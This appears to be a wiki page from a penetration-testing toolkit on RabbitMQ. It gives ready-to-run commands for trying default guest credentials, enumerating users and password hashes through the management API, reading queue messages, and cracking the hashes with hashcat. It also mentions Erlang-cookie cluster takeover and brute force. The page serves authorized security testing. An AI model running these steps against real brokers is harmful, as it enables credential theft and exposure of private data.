---
service: rabbitmq
title: RabbitMQ
ports: 5672, 5671, 15672, 15671, 25672
aliases: amqp, rabbit
---

# RabbitMQ — quick wins

**When you see it:** 15672/tcp open (management HTTP) or 15671/tcp open (management
HTTPS) — try `guest:guest` against the management API immediately. `enum-rabbitmq.sh`
is management-API only; it does not touch 5672 AMQP, 5671 AMQPS, or 25672 Erlang
clustering, so those are separate workflows the operator drives by hand. The `guest`
account is restricted to `127.0.0.1` on RabbitMQ ~3.6 and later via `loopback_users`,
but Docker images, IoT firmware, and misconfigured deployments routinely disable that
restriction.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the target — get
> sign-off before publishing messages or modifying broker topology.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-rabbitmq.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-rabbitmq.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `5672, 5671, 15672, 15671, 25672`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — AMQP and management endpoint discovery
- **2 / enumeration** — Mgmt API / queue checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v18 mock-listener sweep (v0.36.18): MOCK-REACHED-CLEAN.
- v19 mock-listener sweep v2 (v0.36.19): MOCK-REACHED-CLEAN.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
# AMQP banner (optional, separate from the dispatcher)
nmap -sV --script amqp-info -p 5672 H

# Management-API probe — scheme is HTTPS iff port is 15671, else HTTP
curl -ksI -u guest:guest http://H:15672/api/overview    # 200 = guest/guest works
curl -ksI -u guest:guest https://H:15671/api/overview   # TLS management variant

# If guest is blocked but you have operator-supplied creds, export them and
# rerun the dispatcher — ENUM_USER/ENUM_PASS drive the authenticated phase:
ENUM_USER=admin ENUM_PASS='…' aranum enum --service rabbitmq --targets targets.txt

# Manual follow-ups once guest is confirmed
curl -s -u guest:guest http://H:15672/api/nodes      # cluster nodes, memory, disk
curl -s -u guest:guest http://H:15672/api/users      # user accounts + password hashes
```

## Quick wins

### Authenticate and enumerate via management API
```sh
# overview: version, queues, connections, consumers
curl -s -u USER:PASS http://H:15672/api/overview | python3 -m json.tool

# list all virtual hosts
curl -s -u USER:PASS http://H:15672/api/vhosts

# list all queues with message counts
curl -s -u USER:PASS "http://H:15672/api/queues" | \
  python3 -c "import sys,json; [print(q['vhost'],q['name'],q['messages']) for q in json.load(sys.stdin)]"
```
*Why:* the management REST API exposes broker state one endpoint at a time —
`api/overview`, `api/users`, `api/vhosts`, `api/exchanges`, `api/queues`,
`api/connections`, `api/channels`, `api/permissions` — so a full picture requires
several authenticated calls, not one. The dispatcher collects the first eight on a
guest hit and the first five on an operator-cred hit; **bindings, consumers, policies,
and `api/nodes`** are not collected automatically, so pull them by hand with
`curl -s -u USER:PASS "http://H:15672/api/bindings"` and friends once you decide you
need them.

### Read messages from a queue ✏️
```sh
# peek up to 10 messages (requeues them if ackmode is ack_requeue_true)
curl -s -u USER:PASS \
  "http://H:15672/api/queues/%2F/QUEUENAME/get" \
  -X POST -H 'Content-Type: application/json' \
  -d '{"count":10,"ackmode":"ack_requeue_true","encoding":"auto"}'
```
*Why:* queues often contain inter-service API calls, job payloads, credentials passed
between microservices, or PII. `ack_requeue_true` reads without consuming messages
(non-destructive in most scenarios, but does briefly dequeue them).

### Crack stored password hashes
```sh
# RabbitMQ hashes: SHA-256 or SHA-512 of (4-byte salt || password), base64-encoded
# extract from /api/users response, then:
echo '<BASE64_HASH>' | base64 -d | xxd -pr -c128 | \
  perl -pe 's/^(.{8})(.*)/$2:$1/' > rabbit.hash
hashcat -m 1420 --hex-salt rabbit.hash /usr/share/wordlists/rockyou.txt
```
*Why:* cracking the hash yields the password for use on AMQP, management UI, or any
reused credential on the host.

### AMQP protocol probe (no management plugin)
```sh
python3 - <<'EOF'
import amqp
conn = amqp.connection.Connection(host="H", port=5672, userid="guest", password="guest", virtual_host="/")
conn.connect()
print("mechanisms:", conn.mechanisms)
for k,v in conn.server_properties.items():
    print(k, v)
conn.close()
EOF
```
*Why:* when the management plugin (15672) is absent, the AMQP protocol itself leaks version
and capability metadata on successful authentication.

## aranum helpers
- `aranumtoolkit/network/enum-rabbitmq.sh` — two-phase management-API probe over
  `curl`: (1) unauthenticated `guest:guest` HEAD against `/api/overview`, and on
  HTTP 200 it pulls `api/overview,users,vhosts,exchanges,queues,connections,channels,permissions`
  into `guest_*.json`; (2) if `ENUM_USER` **and** `ENUM_PASS` are both set in the
  environment, it reruns the HEAD with those creds and on 200 pulls the five
  endpoints `api/overview,users,vhosts,exchanges,queues` into `auth_*.json`. Scheme
  is HTTPS iff port is exactly `15671`, otherwise HTTP — the per-target port comes
  from the parsed targets list, not from a port scan. The dispatcher does not touch
  5672 AMQP, 5671 AMQPS, 25672 Erlang, or the management UI (`/`); it has no port
  scanner and no AMQP client.

A missing curl (not installed) stops the RabbitMQ dispatcher with a dependency-skipping line before it can reach `/api/overview`.


## Gotchas
- **`ENUM_USER`/`ENUM_PASS` drive the authenticated phase.** If guest is blocked,
  export these into the environment before invoking the dispatcher and the
  authenticated phase will run; review `auth_*.json` under the per-target output
  directory. No CLI flag exposes these — only the environment.
- **A connection-failure response (HTTP 000) on the guest probe skips the target
  entirely.** The `guest:guest` HEAD runs unconditionally first; if it fails to
  connect (firewall, wrong port, TLS mismatch on 15671), the dispatcher `continue`s
  past this target and operator-supplied creds are **never tried** against it.
  Confirm reachability with a manual `curl -ksI` before assuming the target is
  clean, especially on hosts where you expect the management plugin to be off.
- **Guest and auth phases collect different endpoint sets.** Guest hits capture
  `connections`, `channels`, and `permissions`; the operator-cred hit does not. If
  you need per-vhost permissions or live connection state from an authenticated
  session, fetch them by hand after the dispatcher lands.
- `guest:guest` is restricted to `127.0.0.1` by the `loopback_users` config key on
  RabbitMQ ~3.6 and later; remote exposure almost always means a custom image or
  explicit `loopback_users = none`. Always test remotely before assuming it is blocked.
- The management plugin must be enabled (`rabbitmq-plugins enable rabbitmq_management`);
  15672 / 15671 will be absent if it is not loaded.
- Port 25672 is the Erlang distribution / clustering port — if the Erlang cookie is
  guessable (default `rabbit` or leaked from `/proc`), you can join the cluster as a node
  (separate Erlang cookie RCE technique, out of scope here).
- AMQP 1.0 (RabbitMQ 4.x) may share port 5672 with AMQP 0-9-1; use a 1.0-capable client
  if 0-9-1 connections are refused.
- Quick wins here are genuinely thin without management API access — if 15672/15671 is
  absent and 5672 requires non-default creds, move to brute-force before investing further.

## Sources
- HackTricks `5671-5672-pentesting-amqp` and `15672-pentesting-rabbitmq-management`
  (hacktricks.wiki); Hackviser RabbitMQ; RabbitMQ official docs (access control,
  loopback_users).

When default credentials (`guest:guest` or a seeded user) worked, the dispatcher emits an AUTH OK line — treat successful auth on the management API as working credentials for the whole AMQP surface.

<!-- rev10:capabilities:start -->
<!-- synced from enum-rabbitmq.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`

### External tools used

`curl`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-rabbitmq.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `rabbitmq:3-management`

**Wire-protocol surface:** rabbitmq:3-management serves AMQP on 5672/tcp + management HTTP on 15672/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.04s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

